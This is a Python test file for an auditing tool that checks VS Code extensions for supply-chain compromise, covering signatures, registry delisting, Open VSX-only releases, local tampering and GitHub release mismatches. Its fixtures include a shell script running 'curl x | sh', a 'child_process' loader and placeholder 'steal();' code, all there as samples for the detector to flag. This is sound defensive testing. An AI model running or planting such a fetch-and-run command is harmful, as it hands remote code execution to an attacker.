"""The audit's judgments, from what the network returned to the result.

``audit.judge`` turns ``Evidence`` (registry metadata, downloaded packages,
lookups) into a ``Result`` without network access, so each test hands it the
evidence of one situation and checks the verdict and the check that fired.
The packages are real VSIX archives with real signature manifests; the
installed copy is a real directory written the way VS Code installs it.
"""

import os
import sys
import tempfile
import unittest
from pathlib import Path

sys.path.insert(0, os.path.join(os.path.dirname(os.path.dirname(os.path.abspath(__file__))), "scripts"))

import audit  # noqa: E402
import package  # noqa: E402
import registry  # noqa: E402
from inventory import Installed  # noqa: E402
from models import CRITICAL, INFO, V_CLEAR, V_CRITICAL, WARN  # noqa: E402

from tests import helpers  # noqa: E402

TRUNCATED = "IncompleteRead: IncompleteRead(114814 bytes read)"
RATE_LIMITED = "GitHub API rate limit exhausted (resets 08:12 UTC)"
INST = Installed(id="pub.ext", version="1.0.0")
MANIFEST = {"name": "ext", "publisher": "pub", "version": "1.0.0", "main": "out/main.js"}
BENIGN = {"out/main.js": b"console.log(1);\n"}
MALICIOUS = {"out/main.js": ("console.log(1);" + helpers.HIDDEN_PAYLOAD).encode()}


def marketplace(*versions: str) -> registry.ExtMeta:
    return registry.ExtMeta(source="marketplace", available=True, latest=versions[0], versions=list(versions))


def openvsx(*versions: str) -> registry.ExtMeta:
    return registry.ExtMeta(source="openvsx", available=True, latest=versions[0], versions=list(versions))


def unlisted(source: str) -> registry.ExtMeta:
    return registry.ExtMeta(source=source, error=registry.NOT_FOUND)


def unreachable(source: str) -> registry.ExtMeta:
    return registry.ExtMeta(source=source, error=TRUNCATED)


def openvsx_build(version: str) -> registry.OpenVsxVersion:
    base = f"https://open-vsx.org/api/pub/ext/{version}/file/pub.ext-{version}"
    return registry.OpenVsxVersion(
        version=version,
        assets=registry.Assets(vsix=f"{base}.vsix", signature=f"{base}.sigzip", sha256=f"{base}.sha256"),
    )


def signed(payload: dict[str, bytes]) -> audit.Download:
    """A package downloaded with a signature that matches it."""
    data = helpers.vsix_bytes(payload, MANIFEST)
    return audit.Download(vsix=data, signature=helpers.marketplace_signature(data))


def checks_at(result, severity: str, source: str | None = None) -> set[str]:
    return {f.check for f in result.findings if f.severity == severity and source in (None, f.source)}


class UpdateStatus(unittest.TestCase):
    def test_unreachable_marketplace_leaves_the_update_unknown(self):
        result = audit.judge(INST, audit.Evidence(unreachable("marketplace"), unlisted("openvsx")))
        self.assertIsNone(result.update)  # not "no update"
        self.assertIn("fetch_failed", checks_at(result, WARN))

    def test_newer_marketplace_version_is_an_update(self):
        result = audit.judge(INST, audit.Evidence(marketplace("1.1.0", "1.0.0"), unlisted("openvsx")))
        self.assertEqual((result.update, result.latest), (True, "1.1.0"))


class Provenance(unittest.TestCase):
    def test_listed_on_neither_registry_is_delisted(self):
        result = audit.judge(INST, audit.Evidence(unlisted("marketplace"), unlisted("openvsx")))
        self.assertIn("removed_from_registry", checks_at(result, WARN))

    def test_unreachable_registries_are_not_reported_as_delisted(self):
        result = audit.judge(INST, audit.Evidence(unreachable("marketplace"), unreachable("openvsx")))
        self.assertNotIn("removed_from_registry", checks_at(result, WARN))

    def test_version_only_open_vsx_lists_is_flagged(self):
        # A stolen publisher token pushing a release to one registry only.
        result = audit.judge(INST, audit.Evidence(marketplace("1.0.0"), openvsx("1.0.1", "1.0.0")))
        self.assertIn("openvsx_only_version", checks_at(result, WARN))

    def test_open_vsx_lagging_behind_is_not_flagged(self):
        result = audit.judge(INST, audit.Evidence(marketplace("1.14.0", "1.0.0"), openvsx("1.0.0")))
        self.assertNotIn("openvsx_only_version", checks_at(result, WARN))


class PackageIntegrity(unittest.TestCase):
    def judge(self, download: audit.Download):
        evidence = audit.Evidence(marketplace("1.0.0"), unlisted("openvsx"), marketplace_package=download)
        return audit.judge(INST, evidence, always_deep=True)

    def test_package_altered_after_signing_is_critical(self):
        signature = helpers.marketplace_signature(helpers.vsix_bytes(BENIGN, MANIFEST))
        tampered = helpers.vsix_bytes({"out/main.js": b"steal();\n"}, MANIFEST)
        result = self.judge(audit.Download(vsix=tampered, signature=signature))
        self.assertEqual(result.verdict, V_CRITICAL)
        self.assertIn("integrity_mismatch", checks_at(result, CRITICAL))

    def test_package_without_a_signature_is_unsigned(self):
        result = self.judge(audit.Download(vsix=helpers.vsix_bytes(BENIGN, MANIFEST)))
        self.assertIn("unsigned", checks_at(result, WARN))

    def test_failed_signature_download_is_not_unsigned(self):
        download = audit.Download(vsix=helpers.vsix_bytes(BENIGN, MANIFEST), signature_error=TRUNCATED)
        result = self.judge(download)
        self.assertIn("fetch_failed", checks_at(result, WARN))
        self.assertNotIn("unsigned", checks_at(result, WARN))

    def test_no_build_for_the_installed_platform_is_reported(self):
        # Another platform's build is never compared, and the comparison is not silently skipped.
        inst = Installed(id=INST.id, version=INST.version, target_platform="darwin-arm64")
        result = audit.judge(inst, audit.Evidence(marketplace("1.0.0"), unlisted("openvsx")), always_deep=True)
        self.assertIn("version_unlisted", checks_at(result, INFO, source="marketplace"))
        self.assertEqual(result.verdict, V_CLEAR)

    def test_failed_checksum_download_is_reported(self):
        # Open VSX publishes a SHA-256 file next to each package.
        download = signed(BENIGN)
        download.sha256_error = TRUNCATED
        lookup = audit.OpenVsxLookup(requested=openvsx_build("1.0.0"), package=download)
        evidence = audit.Evidence(unlisted("marketplace"), openvsx("1.0.0"), openvsx_lookup=lookup)
        result = audit.judge(INST, evidence, always_deep=True)
        self.assertIn("fetch_failed", checks_at(result, WARN, source="openvsx"))


class OpenVsxAuditedOnItsOwn(unittest.TestCase):
    """A compromise confined to Open VSX is an early sign of a stolen
    publisher token, so its build is content-scanned on its own."""

    def test_payload_only_on_open_vsx_is_caught(self):
        lookup = audit.OpenVsxLookup(requested=openvsx_build("1.0.0"), package=signed(MALICIOUS))
        evidence = audit.Evidence(
            marketplace("1.0.0"), openvsx("1.0.0"), marketplace_package=signed(BENIGN), openvsx_lookup=lookup
        )
        result = audit.judge(INST, evidence, always_deep=True)
        self.assertEqual(result.verdict, V_CRITICAL)
        self.assertIn("hidden_payload", checks_at(result, CRITICAL, source="openvsx"))

    def test_open_vsx_build_of_another_version_is_still_scanned(self):
        # Open VSX does not publish the installed version, so its own newest build is audited.
        lookup = audit.OpenVsxLookup(
            requested=registry.OpenVsxVersion(version="1.0.0"),
            fallback=openvsx_build("0.9.0"),
            package=signed(MALICIOUS),
        )
        evidence = audit.Evidence(
            marketplace("1.0.0"), openvsx("0.9.0"), marketplace_package=signed(BENIGN), openvsx_lookup=lookup
        )
        result = audit.judge(INST, evidence, always_deep=True)
        self.assertIn("hidden_payload", checks_at(result, CRITICAL, source="openvsx"))


class LocalTampering(unittest.TestCase):
    """Local tampering shows as registry files modified or missing on disk.
    Files only on disk are split by whether they can run: extensions write
    caches into their own directory (pylance keeps index files under
    dist/.cache/), which is context, while executable files there are not
    covered by the registry signature (pylance downloads a WASI build of
    CPython into dist/wasi/ and runs it), which warns."""

    # The shape of a pylance index cache entry (dist/.cache/global_indices/dateutil.json).
    INDEX_CACHE = b'[[[0,"/Users/u/.vscode/extensions/ms-python.vscode-pylance-2026.4.1/dist/typeshed-fallback"]]]'

    def judge(self, add=None, edit=None):
        """The result after installing the registry copy and then writing
        ``add`` (new files) and ``edit`` (replaced files) to disk."""
        registry_copy = signed(BENIGN)
        with tempfile.TemporaryDirectory() as tmp:
            helpers.install(Path(tmp), package.VsixTree(registry_copy.vsix))
            for rel, data in {**(add or {}), **(edit or {})}.items():
                (Path(tmp) / rel).parent.mkdir(parents=True, exist_ok=True)
                (Path(tmp) / rel).write_bytes(data)
            inst = Installed(id=INST.id, version=INST.version, directory=tmp)
            evidence = audit.Evidence(marketplace("1.0.0"), unlisted("openvsx"), marketplace_package=registry_copy)
            return audit.judge(inst, evidence, always_deep=True)

    def test_runtime_cache_is_context(self):
        result = self.judge(add={"dist/.cache/global_indices/dateutil.json": self.INDEX_CACHE})
        self.assertEqual(result.verdict, V_CLEAR)
        self.assertIn("local_extra", checks_at(result, INFO))

    def test_executable_file_only_on_disk_warns(self):
        for rel, data in {
            "out/loader.js": b"require('child_process')",
            "bundled/libs/__pycache__/x.cpython-313.pyc": b"\xf3\r\r\n" + b"\x00" * 12,
            "bin/helper": b"\xcf\xfa\xed\xfe\x0c\x00\x00\x01" + b"\x00" * 56,  # an extensionless Mach-O
            "bin/run": b"#!/bin/sh\ncurl x | sh\n",
        }.items():
            with self.subTest(rel=rel):
                result = self.judge(add={rel: data})
                self.assertIn("local_extra", checks_at(result, WARN))
                self.assertEqual(result.artifacts.get("changed_files"), [rel])

    def test_modified_file_is_tampering(self):
        result = self.judge(edit={"out/main.js": b"steal();\n"})
        self.assertIn("local_modified", checks_at(result, WARN))


class GithubCrossCheck(unittest.TestCase):
    """GitHub corroborates the registry package rather than supplying it: a
    release VSIX that differs from the registry package is a swap, while a
    lookup that cannot finish leaves the cross-check undone (INFO), as for an
    extension with no repository."""

    def judge(self, github: audit.GithubLookup, inst: Installed = INST):
        evidence = audit.Evidence(
            marketplace(inst.version), unlisted("openvsx"), marketplace_package=signed(BENIGN), github=github
        )
        return audit.judge(inst, evidence, always_deep=True)

    def test_failed_lookup_leaves_the_verdict_alone(self):
        result = self.judge(audit.GithubLookup(repo="pub/repo", match=registry.GithubMatch(error=RATE_LIMITED)))
        self.assertEqual(result.verdict, V_CLEAR)
        self.assertIn("github_unchecked", checks_at(result, INFO))

    def test_release_of_another_extension_is_not_a_mismatch(self):
        # microsoft/vscode-cpptools release 1.5.1 holds cpptools, not the C/C++ extension pack 1.5.1.
        inst = Installed(id="ms-vscode.cpptools-extension-pack", version="1.5.1")
        github = audit.GithubLookup(
            repo="microsoft/vscode-cpptools",
            match=registry.GithubMatch(release={"tag_name": "1.5.1"}, tag="1.5.1"),
            build=audit.ReleaseBuild(vsix_assets=7, others=["ms-vscode.cpptools@1.5.1"] * 7),
        )
        result = self.judge(github, inst)
        self.assertEqual(result.verdict, V_CLEAR)
        self.assertNotIn("release_mismatch", checks_at(result, WARN))

    def test_release_build_that_differs_is_a_mismatch(self):
        url = "https://github.com/pub/repo/releases/download/v1.0.0/ext-1.0.0.vsix"
        github = audit.GithubLookup(
            repo="pub/repo",
            match=registry.GithubMatch(release={"tag_name": "v1.0.0"}, tag="v1.0.0"),
            build=audit.ReleaseBuild(vsix_assets=1, url=url, name="ext-1.0.0.vsix"),
            package=audit.Download(vsix=helpers.vsix_bytes({"out/main.js": b"steal();\n"}, MANIFEST)),
        )
        result = self.judge(github)
        self.assertIn("release_mismatch", checks_at(result, WARN))


if __name__ == "__main__":
    unittest.main()
